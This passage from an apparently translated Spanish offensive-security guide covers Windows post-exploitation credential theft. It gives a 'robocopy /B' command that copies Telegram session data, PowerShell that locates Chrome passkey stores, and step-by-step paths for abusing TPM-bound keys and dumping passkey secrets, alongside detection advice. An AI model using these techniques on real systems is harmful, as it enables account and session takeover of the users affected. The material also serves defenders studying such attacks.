Si las lecturas normales fallan y el token del proceso **ya contiene y tiene habilitado** `SeBackupPrivilege`, el acceso compatible con copias de seguridad ofrece una alternativa; no obtiene el privilegio ni eleva el proceso. `CreateFileW` con `FILE_FLAG_BACKUP_SEMANTICS` puede solicitar semántica de copia de seguridad o restauración y omitir las comprobaciones de seguridad de archivos cuando están presentes los privilegios necesarios en el token, pero la marca por sí sola no supera un bloqueo de uso compartido incompatible.<sup>[[10]](#references)[[11]](#references)</sup>

Para archivos activos bloqueados, cree o lea una **copia de sombra del volumen**; para archivos bloqueados por ACL, `robocopy /B` usa el modo de copia de seguridad y omite las ACL de archivos y directorios.<sup>[[10]](#references)[[12]](#references)</sup>

```cmd
whoami /priv
robocopy "%APPDATA%\Telegram Desktop\tdata" "C:\Temp\tdata" /E /B
```

Un implante que tenga en cuenta el ancho de banda puede enviar primero solo el inventario de rutas de archivo, recibir un identificador de instantánea junto con las rutas que ya están almacenadas en el C2 y cargar únicamente los archivos que falten. Por lo tanto, las pequeñas transferencias incrementales tras la enumeración recursiva de `tdata` pueden seguir representando un robo de sesión exitoso.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-containment"></span>Detección y contención

Correlacione el acceso recursivo a `tdata` por parte de un proceso que no sea de Telegram con la habilitación de `SeBackupPrivilege`, aperturas de archivos con semántica de copia de seguridad, actividad de VSS o un proceso secundario `robocopy.exe` que use `/B`. Busque también la enumeración rápida de `%APPDATA%` y `%LOCALAPPDATA%\Packages`, seguida de conexiones salientes del mismo proceso. Tras una vulneración, use **Ajustes → Dispositivos** (o **Privacidad y seguridad → Sesiones activas**) para terminar las sesiones no reconocidas; habilitar la verificación en dos pasos por sí sola no revoca una autorización que ya ha sido robada.<sup>[[10]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="passkeys--webauthn-credential-theft-from-chrome-on-windows"></span>Robo de credenciales de Passkeys / WebAuthn de Chrome en Windows

Si se obtiene ejecución de código como **usuario víctima** en un equipo Windows que usa **Chrome + passkeys sincronizadas con el Administrador de contraseñas de Google**, las passkeys se convierten en un objetivo interesante tras la explotación, incluso **sin permisos de administrador/SYSTEM**.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="interesting-local-artifacts"></span>Artefactos locales de interés

```text
%LocalAppData%\Google\Chrome\User Data\<Profile>\Sync Data\LevelDB
%LocalAppData%\Google\Chrome\User Data\<Profile>\passkey_enclave_state
```

- **`Sync Data\LevelDB`** almacena registros **`WebauthnCredentialSpecifics`** codificados en protobuf. Un proceso del mismo usuario puede enumerar el **ID de RP**, el **nombre de usuario**, el **ID de credencial** y el material cifrado de la clave privada de las passkeys sincronizadas.<sup>[[5]](#references)</sup>
- **`passkey_enclave_state`** almacena el estado local de inscripción del dispositivo, como **`wrapped_identity_private_key`** y el secreto envuelto que se usa para recuperar las credenciales sincronizadas.<sup>[[4]](#references)</sup>

Evaluación rápida:

```powershell
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data" -Recurse -Force |
  Where-Object { $_.FullName -match 'passkey_enclave_state|Sync Data\\LevelDB' } |
  Select-Object FullName, Length, LastWriteTime
```

### <span class="translation-source-anchor" id="tpm-bound-key-blobs-can-still-be-abused-as-a-local-signing-oracle"></span>Los blobs de claves vinculadas al TPM aún pueden aprovecharse como oráculo local de firma

Si el navegador exporta una clave de identidad respaldada por TPM como **`NCRYPT_OPAQUE_KEY_BLOB`** y almacena ese blob en un estado accesible para el usuario, el malware **no** necesita extraer la clave privada sin procesar. Basta con volver a importar el blob en la **misma máquina** y pedir al TPM local que firme datos controlados por el atacante:<sup>[[4]](#references)[[6]](#references)</sup>

```c
NCryptOpenStorageProvider(...)
NCryptImportKey(..., NCRYPT_OPAQUE_KEY_BLOB, ...)
NCryptSignHash(...)
```

Esto significa que **la vinculación al hardware impide la exportación fuera del dispositivo, pero no el uso por el mismo usuario en el endpoint comprometido**.

### <span class="translation-source-anchor" id="practical-abuse-paths"></span>Vías prácticas de abuso

1. **Suplantación de passkey / retransmisión de identidad del dispositivo**<sup>[[4]](#references)</sup>
   - Enumerar `WebauthnCredentialSpecifics` desde LevelDB de Chrome.
   - Iniciar sesión con una passkey y obtener un desafío WebAuthn nuevo.
   - Usar el blob `wrapped_identity_private_key` robado en el TPM de la víctima para firmar la vinculación de la solicitud del autenticador en la nube.
   - Retransmitir la aserción devuelta a la parte confiante.
   - Esto es especialmente valioso cuando la RP acepta `userVerification=preferred` o no rechaza las aserciones con **`UV=0`**.
2. **Secuestro de clave UV pendiente**<sup>[[4]](#references)</sup>
   - Forzar una nueva incorporación eliminando `passkey_enclave_state` o enviando una operación `device/forget` firmada válida.
   - Si la incorporación deja el dispositivo en **`uv_key_pending`**, registrar una clave pública UV controlada por el atacante.
   - Si el proveedor no verifica la atestación ni el origen de hardware seguro de la nueva clave UV, las firmas posteriores de la clave del atacante se tratan como **`UV=1`**.
3. **Robo del secreto maestro / recuperación de SDS**<sup>[[4]](#references)</sup>
   - Forzar la recuperación o la reincorporación para que Chrome obtenga el secreto maestro de las passkeys sincronizadas.
   - Vigilar la recreación o modificación de `passkey_enclave_state` y, a continuación, volcar la memoria de Chrome mientras el **secreto del dominio de seguridad (SDS)** en texto sin formato reside en ella.
   - Usar el SDS recuperado para descifrar los campos cifrados de cada registro `WebauthnCredentialSpecifics` y recuperar claves privadas WebAuthn portátiles.

### <span class="translation-source-anchor" id="dfir--detection-ideas"></span>Ideas para DFIR / detección

- Supervisar la **eliminación/recreación** de `passkey_enclave_state`.<sup>[[4]](#references)</sup>
- Generar una alerta ante accesos anómalos a **`Sync Data\LevelDB`** de Chrome por parte de procesos que no sean el navegador.
- Generar una alerta ante **volcados de memoria de Chrome** o accesos sospechosos a memoria entre procesos.
- Investigar las solicitudes repetidas del **PIN de recuperación de Google Password Manager** o las reincorporaciones inesperadas.
- Recordar que, a menudo, **`signCount`** de WebAuthn no resulta útil para las passkeys sincronizadas, porque puede permanecer constante; por eso, la detección clásica de clones es poco eficaz.
## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Unit 42: una investigación sobre años de operaciones no detectadas dirigidas a sectores de alto valor](https://unit42.paloaltonetworks.com/cl-unk-1068-targets-critical-sectors/)
- [2] [0xdf: HTB/VulnLab JobTwo: phishing con macros VBA de Word mediante SMTP → descifrado de credenciales de hMailServer → Veeam CVE-2023-27532 para obtener SYSTEM](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [3] [Check Point Research: Dentro de Ink Dragon: revelación de la red de retransmisión y el funcionamiento interno de una operación ofensiva sigilosa](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Unit 42: Pass the Passkey: una nueva superficie de ataque en la autenticación sin contraseña](https://unit42.paloaltonetworks.com/passwordless-authentication-security-risks/)
- [5] [Chromium: `webauthn_credential_specifics.proto`](https://chromium.googlesource.com/chromium/src/+/main/components/sync/protocol/webauthn_credential_specifics.proto)
- [6] [Microsoft – `NCryptCreatePersistedKey` / almacenamiento de claves de CNG](https://learn.microsoft.com/en-us/windows/win32/api/ncrypt/nf-ncrypt-ncryptcreatepersistedkey)
- [7] [0xWord – Hackeo de Windows: Ataques a sistemas y redes de Microsoft](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)
- [8] [Cómo funciona realmente el almacén de datos de Active Directory: dentro de NTDS.dit (parte 1)](https://blog.chrisse.se/?p=762)
- [9] [en.hackndo.com - Volcado remoto de contraseñas de LSASS](https://en.hackndo.com/remote-lsass-dump-passwords)
- [10] [Kaspersky Securelist – Armored Likho amplía su arsenal de ciberespionaje con el kit de herramientas Still](https://securelist.com/armored-likho-still-toolkit/121033)
- [11] [Microsoft Learn – función CreateFileW y `FILE_FLAG_BACKUP_SEMANTICS`](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew)
- [12] [Microsoft Learn – modo de copia de seguridad de Robocopy `/B`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [13] [Preguntas frecuentes de Telegram – finalizar sesiones activas](https://telegram.org/faq)
- [14] [Microsoft Learn: protección de credenciales remota y administración restringida](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
- [15] [Microsoft Learn: protección y administración de credenciales](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/credentials-protection-and-management)
- [16] [S12 DumpNTDS.cpp](https://github.com/S12cybersecurity/HandleRedirect/blob/main/DumpNTDS/DumpNTDS/DumpNTDS.cpp)
- [17] [VMkatz: entradas compatibles y guía de inicio rápido](https://github.com/nikaiw/VMkatz)
- [18] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
- [19] [Unit 42 – QUIC and Covert: Nuevos RAT basados en HTTP/3 atacan a gobiernos del sudeste asiático](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
